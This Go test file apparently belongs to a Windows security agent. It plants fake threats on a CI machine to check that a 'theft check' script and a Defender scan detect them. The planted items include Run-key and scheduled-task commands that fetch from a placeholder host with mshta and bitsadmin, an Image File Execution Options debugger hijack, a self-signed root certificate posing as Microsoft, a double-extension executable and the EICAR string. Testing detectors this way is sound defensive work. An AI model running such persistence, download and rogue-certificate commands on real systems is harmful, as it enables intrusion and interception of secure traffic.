//go:build windows

package main

// Runs on a real Windows machine in CI: the data-theft check has to find what is planted here. The
// planted commands are only written down, never run, and point at an address that doesn't exist.

import (
	"context"
	"encoding/json"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func theftCheck(t *testing.T) (items []struct{ Severity, Title, Detail string }, raw string) {
	t.Helper()
	a := &Agent{workDir: t.TempDir()}
	r, err := a.runScript(context.Background(), "theft_check", map[string]string{}, 10*time.Minute, func(l string) { t.Log(l) })
	if err != nil {
		t.Fatal(err)
	}
	var res struct {
		Items           []struct{ Severity, Title, Detail string }
		Checked, Failed []string
		Verdict         string
	}
	if err := json.Unmarshal(r, &res); err != nil {
		t.Fatalf("%v in %s", err, r)
	}
	if len(res.Failed) > 0 || len(res.Checked) != 9 || res.Verdict == "" {
		t.Errorf("checked %q, failed %q, verdict %q", res.Checked, res.Failed, res.Verdict)
	}
	return res.Items, string(r)
}

func TestWindowsTheftCheck(t *testing.T) {
	if !isAdmin() {
		t.Skip("needs administrator rights")
	}
	before, _ := theftCheck(t)
	for _, i := range before {
		t.Logf("before: %s: %s: %s", i.Severity, i.Title, i.Detail)
	}

	for _, i := range before { // public ones that Windows trusts by itself
		for _, ca := range []string{"HARICA", "DigiCert", "QuoVadis", "SwissSign"} {
			if strings.Contains(i.Title, "certificates") && strings.Contains(i.Detail, ca) {
				t.Errorf("reported a normal public certificate: %s", i.Detail)
			}
		}
	}
	roots, _ := exec.Command(powershellPath(), "-NoProfile", "-Command", `$env:PSModulePath = [Environment]::GetEnvironmentVariable('PSModulePath', 'Machine')
$l = [BitConverter]::ToString((Get-ItemProperty HKLM:\SOFTWARE\Microsoft\SystemCertificates\AuthRoot\AutoUpdate).EncodedCtl).Replace('-', ''); "list: $($l.Length / 2) bytes"
Get-ChildItem Cert:\LocalMachine\Root | Where-Object { -not $l.Contains("0414$($_.Thumbprint)") } | ForEach-Object { "$($_.Thumbprint) $($_.NotAfter.ToString('yyyy-MM-dd')) $($_.Subject)" }`).CombinedOutput()
	t.Logf("in Root but not on the Windows list: %s", roots)

	run := func(name string, args ...string) {
		t.Helper()
		if out, err := exec.Command(name, args...).CombinedOutput(); err != nil {
			t.Fatalf("%s %v: %v %s", name, args, err, out)
		}
	}
	home, _ := os.UserHomeDir()
	exe := filepath.Join(home, "Downloads", "turbo-test.exe")
	doc := filepath.Join(home, "Downloads", "turbo-invoice.pdf.exe")
	list := filepath.Join(home, "Documents", "Passwords turbotest.txt")
	ext := filepath.Join(home, `AppData\Local\Google\Chrome\User Data\TurboTest`)
	os.MkdirAll(filepath.Join(ext, `Extensions\aaaa\1.0`), 0755)
	os.MkdirAll(filepath.Dir(exe), 0755)
	os.MkdirAll(filepath.Dir(list), 0755)
	defer os.RemoveAll(ext)
	for p, body := range map[string]string{doc: "not a program", list: "x", filepath.Join(ext, "Preferences"): "{}",
		filepath.Join(ext, `Extensions\aaaa\1.0\manifest.json`): `{"name":"Turbo side one","permissions":["cookies"],"host_permissions":["<all_urls>"]}`} {
		if err := os.WriteFile(p, []byte(body), 0644); err != nil {
			t.Fatal(err)
		}
		defer os.Remove(p)
	}
	// This test program is unsigned, so a copy of it in Downloads is what the check should notice.
	self, _ := os.Executable()
	in, err := os.Open(self)
	if err != nil {
		t.Fatal(err)
	}
	outf, err := os.Create(exe)
	if err != nil {
		t.Fatal(err)
	}
	io.Copy(outf, in)
	in.Close()
	outf.Close()
	defer os.Remove(exe)
	sleeper := exec.Command(exe, "-test.run", "TestWindowsSleeper")
	sleeper.Env = append(os.Environ(), "TURBO_SLEEPER=1")
	if err := sleeper.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { sleeper.Process.Kill(); sleeper.Wait() }()

	const runKey = `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
	const mru = `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`
	const ifeo = `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\turbotest.exe`
	run("reg", "add", runKey, "/v", "TurboTestWeb", "/d", `mshta https://turbo-test.invalid/SECRETTOKEN`, "/f")
	defer exec.Command("reg", "delete", runKey, "/v", "TurboTestWeb", "/f").Run()
	run("reg", "add", runKey, "/v", "TurboTestExe", "/d", `"`+exe+`" /quiet`, "/f")
	defer exec.Command("reg", "delete", runKey, "/v", "TurboTestExe", "/f").Run()
	run("reg", "add", mru, "/v", "turbotest", "/d", `cmd /c start https://turbo-test.invalid/\1`, "/f")
	defer exec.Command("reg", "delete", mru, "/v", "turbotest", "/f").Run()
	run("reg", "add", ifeo, "/v", "Debugger", "/d", `C:\Windows\notepad.exe`, "/f")
	defer exec.Command("reg", "delete", ifeo, "/f").Run()
	run("schtasks", "/Create", "/TN", "TurboTestTask", "/TR", "bitsadmin /transfer x https://turbo-test.invalid/a C:\\a", "/SC", "ONCE", "/ST", "23:59", "/F")
	defer exec.Command("schtasks", "/Delete", "/TN", "TurboTestTask", "/F").Run()

	// A certificate that would let its owner read secure websites, posing as one of Microsoft's.
	ps := func(c string) {
		t.Helper()
		run(powershellPath(), "-NoProfile", "-Command", "$ErrorActionPreference = 'Stop'; $env:PSModulePath = [Environment]::GetEnvironmentVariable('PSModulePath', 'Machine'); "+c)
	}
	ps(`$c = New-SelfSignedCertificate -Subject 'CN=Microsoft Turbo Test Root' -CertStoreLocation Cert:\LocalMachine\My; Export-Certificate -Cert $c -FilePath "$env:TEMP\tb.cer" | Out-Null; Import-Certificate -FilePath "$env:TEMP\tb.cer" -CertStoreLocation Cert:\LocalMachine\Root | Out-Null`)
	defer ps(`Get-ChildItem Cert:\LocalMachine\My, Cert:\LocalMachine\Root | Where-Object { $_.Subject -eq 'CN=Microsoft Turbo Test Root' } | Remove-Item`)

	_, got := theftCheck(t)
	t.Log(got)
	for _, want := range []string{"TurboTestWeb", "TurboTestExe", "tricked into running malware", "Opening turbotest.exe starts", "TurboTestTask", "Unsigned program running from a temporary folder", "Turbo Test Root",
		"turbo-invoice.pdf.exe", "Turbo side one", "copy logins (cookies)", "Files that look like password lists"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q", want)
		}
	}
	for _, leak := range []string{"SECRETTOKEN", "turbo-test.invalid", "Passwords turbotest"} { // results can go to an AI or into a report
		if strings.Contains(got, leak) {
			t.Errorf("%q is in the result", leak)
		}
	}
	if strings.Contains(got, filepath.Base(self)) {
		t.Error("the check flagged the program that runs it")
	}
}

// Not a test: the copy started above just waits here to be found.
func TestWindowsSleeper(t *testing.T) {
	if os.Getenv("TURBO_SLEEPER") == "1" {
		time.Sleep(5 * time.Minute)
	}
}

// Defender must not take the script itself for malware: it names the tricks it looks for.
func TestWindowsDefenderAcceptsTheftCheck(t *testing.T) {
	cli := filepath.Join(os.Getenv("ProgramFiles"), "Windows Defender", "MpCmdRun.exe")
	if _, err := os.Stat(cli); err != nil {
		t.Skip("no Defender command line here")
	}
	b, err := scriptFS.ReadFile("scripts/theft_check.ps1")
	if err != nil {
		t.Fatal(err)
	}
	scanEverything(t)
	p := filepath.Join(t.TempDir(), "theft_check.ps1")
	os.WriteFile(p, b, 0644)
	self, _ := os.Executable()
	for _, f := range []string{p, self} {
		out, err := exec.Command(cli, "-Scan", "-ScanType", "3", "-File", f, "-DisableRemediation").CombinedOutput()
		t.Logf("%s: %v\n%s", f, err, out)
		if strings.Contains(string(out), "Threat  ") {
			t.Errorf("Defender flags %s", f)
		}
	}
}

func scanEverything(t *testing.T) {
	t.Helper()
	// GitHub's machines exclude whole drives from scanning, which would make this test pass unseen.
	if os.Getenv("GITHUB_ACTIONS") != "true" {
		return
	}
	ps := func(c string) string {
		out, err := exec.Command(powershellPath(), "-NoProfile", "-Command", "$env:PSModulePath = [Environment]::GetEnvironmentVariable('PSModulePath', 'Machine'); "+c).CombinedOutput()
		if err != nil {
			t.Fatalf("%v %s", err, out)
		}
		return string(out)
	}
	ps(`Remove-MpPreference -ExclusionPath 'C:\','D:\'`)
	t.Cleanup(func() { exec.Command(powershellPath(), "-NoProfile", "-Command", `$env:PSModulePath = [Environment]::GetEnvironmentVariable('PSModulePath', 'Machine'); Add-MpPreference -ExclusionPath 'C:\','D:\'`).Run() })
	t.Log(ps(`$m = Get-MpComputerStatus; "Defender on: $($m.AntivirusEnabled), definitions $($m.AntivirusSignatureLastUpdated), exclusions: $((Get-MpPreference).ExclusionPath)"`))
}

// The scan button itself, with the standard harmless antivirus test file (EICAR) in the startup folder.
func TestWindowsDefenderScan(t *testing.T) {
	if os.Getenv("GITHUB_ACTIONS") != "true" {
		t.Skip("takes minutes and plants a test file")
	}
	scanEverything(t)
	// In two parts, so that antivirus programs don't take this source for the test file.
	eicar := `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-` + `ANTIVIRUS-TEST-FILE!$H+H*`
	p := filepath.Join(os.Getenv("APPDATA"), `Microsoft\Windows\Start Menu\Programs\Startup\turbo-eicar.com`)
	os.MkdirAll(filepath.Dir(p), 0755)
	if err := os.WriteFile(p, []byte(eicar), 0644); err != nil {
		t.Logf("planting: %v", err) // live protection can get there first
	}
	defer os.Remove(p)
	a := &Agent{workDir: t.TempDir()}
	r, err := a.runScript(context.Background(), "defender_scan", map[string]string{"type": "quick"}, 12*time.Minute, func(l string) { t.Log(l) })
	if err != nil {
		out, _ := exec.Command("wevtutil", "qe", "Microsoft-Windows-Windows Defender/Operational", "/c:12", "/rd:true", "/f:text").CombinedOutput()
		t.Fatalf("%v\nDefender's log, newest first:\n%s", err, out)
	}
	t.Logf("%s", r)
	if !strings.Contains(string(r), "EICAR") || !strings.Contains(string(r), "found") || strings.Contains(string(r), "No malware found") {
		t.Error("the scan didn't report the test file")
	}
}
